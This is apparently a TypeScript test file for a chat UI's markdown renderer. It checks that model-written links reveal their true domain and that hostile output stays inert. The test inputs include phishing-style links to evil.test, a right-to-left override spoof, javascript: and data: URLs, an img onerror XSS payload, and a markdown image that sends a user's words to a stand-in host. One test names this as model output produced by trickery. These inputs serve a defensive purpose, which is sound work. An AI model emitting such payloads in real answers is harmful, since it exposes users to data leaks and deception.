import { outcomes } from "@shivaedev/test-story/server/outcomes.ts";
import { agentStory } from "#test/agentStory.ts";

agentStory.it("a link says to which site it leads, unless its words do", [], function* (page) {
	yield* page.says("Where can I read more?");
	yield* page.writes(
		"1",
		[
			"[Your bank](https://evil.test/?said=ada)",
			"[https://bank.test](https://evil.test)",
			"[bank.test](/\\evil.test)",
			"[Read](https://bank.test@evil.test/)",
			"[a **bold** word](//evil.test)",
			"https://good.test/page",
			"[good.test/page](https://good.test/page)",
			"[Today](/today)",
			"[Write](mailto:a@good.test)",
		].join("\n\n"),
	);

	yield* outcomes([
		[
			"the links",
			page.links,
			[
				"Your bank (evil.test)",
				"https://bank.test (evil.test)",
				"bank.test (evil.test)",
				"Read (evil.test)",
				"a bold word (evil.test)",
				"https://good.test/page",
				"good.test/page",
				"Today",
				"Write",
			],
		],
	]);
});

agentStory.it("words that turn the writing around do not turn the site around", [], function* (page) {
	yield* page.says("Where is my bank?");
	yield* page.writes("1", "[\u202Emoc.knab](https://evil.test)");

	yield* outcomes([["the sites", page.linkSites, [" (evil.test)"]]]);
});

agentStory.it("nothing that a model was tricked into writing runs or tells another site what somebody said", [], function* (page) {
	yield* page.says("Hello");
	yield* page.writes(
		"1",
		[
			"[a](javascript:alert(1))",
			"[b](data:text/html,x)",
			"<img src=x onerror=alert(1)>",
			"![secret](https://evil.test/?said=ada)",
			"[![p](https://evil.test/p.png)](https://evil.test)",
		].join("\n\n"),
	);

	yield* outcomes([
		["the links", page.links, ["p (evil.test)"]],
		["loads something", page.loads, false],
	]);
});

agentStory.it("an answer of endless quotes and brackets does not take the page down", [], function* (page) {
	yield* page.says("Hello");
	yield* page.writes("1", `${">".repeat(20_000)}\n\n${"[a](".repeat(5000)}\n\n${"*a _b ".repeat(5000)}`);
	yield* page.ends();

	yield* outcomes([["Ada", () => page.text("output"), "Ada waits"]]);
});
